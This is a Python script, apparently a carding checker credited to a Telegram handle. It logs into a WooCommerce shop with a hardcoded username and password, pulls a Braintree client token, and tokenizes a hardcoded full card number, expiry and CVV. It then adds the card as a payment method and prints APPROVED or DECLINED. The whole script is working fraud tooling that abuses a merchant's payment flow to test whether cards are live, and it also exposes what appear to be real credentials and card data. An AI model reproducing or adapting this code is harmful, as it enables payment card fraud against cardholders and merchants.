import requests
import json
import base64
import re
import uuid
import time
from bs4 import BeautifulSoup

GREEN = "\033[92m"
RED   = "\033[91m"
YELLOW = "\033[93m"
CYAN  = "\033[96m"
RESET = "\033[0m"
BOLD  = "\033[1m"

DEV = "t.me/npnbit4"

def step(n, label, ok=True, fail=False):
    if ok:
        mark = f"{GREEN}+{RESET}"
    elif fail:
        mark = f"{RED}x{RESET}"
    else:
        mark = f"{CYAN}.{RESET}"
    print(f"  {mark} {BOLD}step {n}{RESET} {label}", flush=True)

def nap(s=0.4):
    time.sleep(s)

start = time.time()
step(1, "Initializing session", ok=True)
nap()

session = requests.Session()

headers_1 = {
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    'accept-language': 'en-US,en;q=0.5',
    'cache-control': 'max-age=0',
    'priority': 'u=0, i',
    'referer': 'https://www.kaffn8.com/my-account/',
    'sec-ch-ua': '"Chromium";v="154", "Brave";v="154", "Not A(Brand";v="99"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'same-origin',
    'sec-fetch-user': '?1',
    'sec-gpc': '1',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36',
}

r1 = session.get('https://www.kaffn8.com/my-account/', headers=headers_1)

soup = BeautifulSoup(r1.text, 'html.parser')
lnonce = soup.find('input', {'name': 'woocommerce-login-nonce'})['value']

headers_2 = {
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    'accept-language': 'en-US,en;q=0.5',
    'cache-control': 'max-age=0',
    'content-type': 'application/x-www-form-urlencoded',
    'origin': 'https://www.kaffn8.com',
    'priority': 'u=0, i',
    'referer': 'https://www.kaffn8.com/my-account/',
    'sec-ch-ua': '"Chromium";v="154", "Brave";v="154", "Not A(Brand";v="99"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'same-origin',
    'sec-fetch-user': '?1',
    'sec-gpc': '1',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36',
}

data_1 = {
    'username': 'kibwezi',
    'password': 'TeD8cHUDupVW3r7',
    'rememberme': 'forever',
    'woocommerce-login-nonce': lnonce,
    '_wp_http_referer': '/my-account/',
    'login': 'Log in',
}

r2 = session.post('https://www.kaffn8.com/my-account/', headers=headers_2, data=data_1)
step(2, "Logging in", ok=True)
nap()

headers_3 = {
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    'accept-language': 'en-US,en;q=0.5',
    'priority': 'u=0, i',
    'referer': 'https://www.kaffn8.com/my-account/payment-methods/',
    'sec-ch-ua': '"Chromium";v="154", "Brave";v="154", "Not A(Brand";v="99"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'same-origin',
    'sec-fetch-user': '?1',
    'sec-gpc': '1',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36',
}

r3 = session.get('https://www.kaffn8.com/my-account/add-payment-method/', headers=headers_3)
step(3, "Loading payment page", ok=True)
nap()

soup3 = BeautifulSoup(r3.text, 'html.parser')
html3 = r3.text

woo_nonce = soup3.find('input', {'name': 'woocommerce-add-payment-method-nonce'})['value']
client_token_nonce = re.search(r'"client_token_nonce"\s*:\s*"([^"]+)"', html3).group(1)

headers_4 = {
    'accept': '*/*',
    'accept-language': 'en-US,en;q=0.5',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'origin': 'https://www.kaffn8.com',
    'priority': 'u=1, i',
    'referer': 'https://www.kaffn8.com/my-account/add-payment-method/',
    'sec-ch-ua': '"Chromium";v="154", "Brave";v="154", "Not A(Brand";v="99"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'sec-gpc': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36',
    'x-requested-with': 'XMLHttpRequest',
}

data_4 = {
    'action': 'wc_braintree_credit_card_get_client_token',
    'nonce': client_token_nonce,
}

r4 = session.post('https://www.kaffn8.com/wp-admin/admin-ajax.php', headers=headers_4, data=data_4)

ajax_json = r4.json()
CLIENT_TOKEN = ajax_json['data'] if isinstance(ajax_json['data'], str) else ajax_json['data'].get('clientToken')

token_data = json.loads(base64.b64decode(CLIENT_TOKEN))
AUTH_FINGERPRINT = token_data['authorizationFingerprint']
step(4, "Sending fingerprint", ok=True)
nap()

session_id = str(uuid.uuid4())
correlation_id = session_id[:32]

headers_5 = {
    'accept': '*/*',
    'accept-language': 'en-US,en;q=0.5',
    'authorization': f'Bearer {AUTH_FINGERPRINT}',
    'braintree-version': '2018-05-10',
    'content-type': 'application/json',
    'origin': 'https://assets.braintreegateway.com',
    'priority': 'u=1, i',
    'referer': 'https://assets.braintreegateway.com/',
    'sec-ch-ua': '"Chromium";v="154", "Brave";v="154", "Not A(Brand";v="99"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'cross-site',
    'sec-gpc': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36',
}

json_data = {
    'clientSdkMetadata': {
        'source': 'client',
        'integration': 'custom',
        'sessionId': session_id,
    },
    'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {   tokenizeCreditCard(input: $input) {     token     creditCard {       bin       brandCode       last4       cardholderName       expirationMonth      expirationYear      binData {         prepaid         healthcare         debit         durbinRegulated         commercial         payroll         issuingBank         countryOfIssuance         productId         business         consumer         purchase         corporate       }     }   } }',
    'variables': {
        'input': {
            'creditCard': {
                'number': '4496130001514478',
                'expirationMonth': '05',
                'expirationYear': '2029',
                'cvv': '575',
            },
            'options': {
                'validate': False,
            },
        },
    },
    'operationName': 'TokenizeCreditCard',
}

r5 = session.post('https://payments.braintree-api.com/graphql', headers=headers_5, json=json_data)

r5_json = r5.json()['data']['tokenizeCreditCard']
token = r5_json['token']

headers_6 = {
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    'accept-language': 'en-US,en;q=0.5',
    'cache-control': 'max-age=0',
    'content-type': 'application/x-www-form-urlencoded',
    'origin': 'https://www.kaffn8.com',
    'priority': 'u=0, i',
    'referer': 'https://www.kaffn8.com/my-account/add-payment-method/',
    'sec-ch-ua': '"Chromium";v="154", "Brave";v="154", "Not A(Brand";v="99"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'same-origin',
    'sec-fetch-user': '?1',
    'sec-gpc': '1',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36',
}

data_6 = [
    ('payment_method', 'braintree_credit_card'),
    ('wc-braintree-credit-card-card-type', 'visa'),
    ('wc-braintree-credit-card-3d-secure-enabled', ''),
    ('wc-braintree-credit-card-3d-secure-verified', ''),
    ('wc-braintree-credit-card-3d-secure-order-total', '0.00'),
    ('wc_braintree_credit_card_payment_nonce', token),
    ('wc_braintree_device_data', '{"correlation_id":"10226862-42ae-46d0-ba75-66296b6c"}'),
    ('wc-braintree-credit-card-tokenize-payment-method', 'true'),
    ('wc_braintree_paypal_payment_nonce', ''),
    ('wc-braintree-paypal-context', 'shortcode'),
    ('wc-braintree-paypal_amount', '0.00'),
    ('wc-braintree-paypal_currency', 'USD'),
    ('wc-braintree-paypal_locale', 'en_us'),
    ('wc-braintree-paypal-tokenize-payment-method', 'true'),
    ('woocommerce-add-payment-method-nonce', woo_nonce),
    ('_wp_http_referer', '/my-account/add-payment-method/'),
    ('woocommerce_add_payment_method', '1'),
]

r6 = session.post('https://www.kaffn8.com/my-account/add-payment-method/', headers=headers_6, data=data_6)

r6_text = r6.text

if "payment method added" in r6_text.lower():
    approved = True
    status = "APPROVED"
    message = "CHARGED"
    step(5, "Creating payment method", ok=True)
else:
    matched = None
    for pat in (
        r'Status code\s+[a-z_]+\s*:\s*[^<"]+',
        r'Status code\s+\d+\s*:\s*[^<"]+',
        r'Gateway Rejected[^<"]{0,200}',
        r'Reason:\s*[^<"]+',
        r'(risk_threshold|cvv|avs|insufficient_funds|do_not_honor)',
    ):
        m = re.search(pat, r6_text, re.IGNORECASE)
        if m:
            matched = m.group(0).strip()
            break

    if not matched:
        soup6 = BeautifulSoup(r6_text, 'html.parser')
        err = soup6.find(class_=re.compile(r'woocommerce-error|woocommerce-notice'))
        if err:
            matched = err.get_text(" ", strip=True)

    approved = False
    status = "DECLINED"
    message = matched or r6_text[:200]
    step(5, "Creating payment method", ok=False, fail=True)

step(6, "Confirming", ok=True)

elapsed = round(time.time() - start, 2)

print("")
print(f"{BOLD}{'='*50}{RESET}")
print(f" {CYAN if approved else RED}status:{RESET}    {GREEN if approved else RED}{status}{RESET}")
print(f" {CYAN}message:{RESET}   {message[:150]}")
print(f" {CYAN}time:{RESET}      {elapsed}s")
print(f" {CYAN}dev:{RESET}       {DEV}")
print(f"{BOLD}{'='*50}{RESET}")

print(json.dumps({
    "approved": approved,
    "status": status,
    "message": message,
    "card": "4496130001514478|05|2029|575",
    "time": elapsed,
    "nonce": token,
    "woo_nonce": woo_nonce,
    "dev": DEV,
    "credits": DEV,
}, indent=2))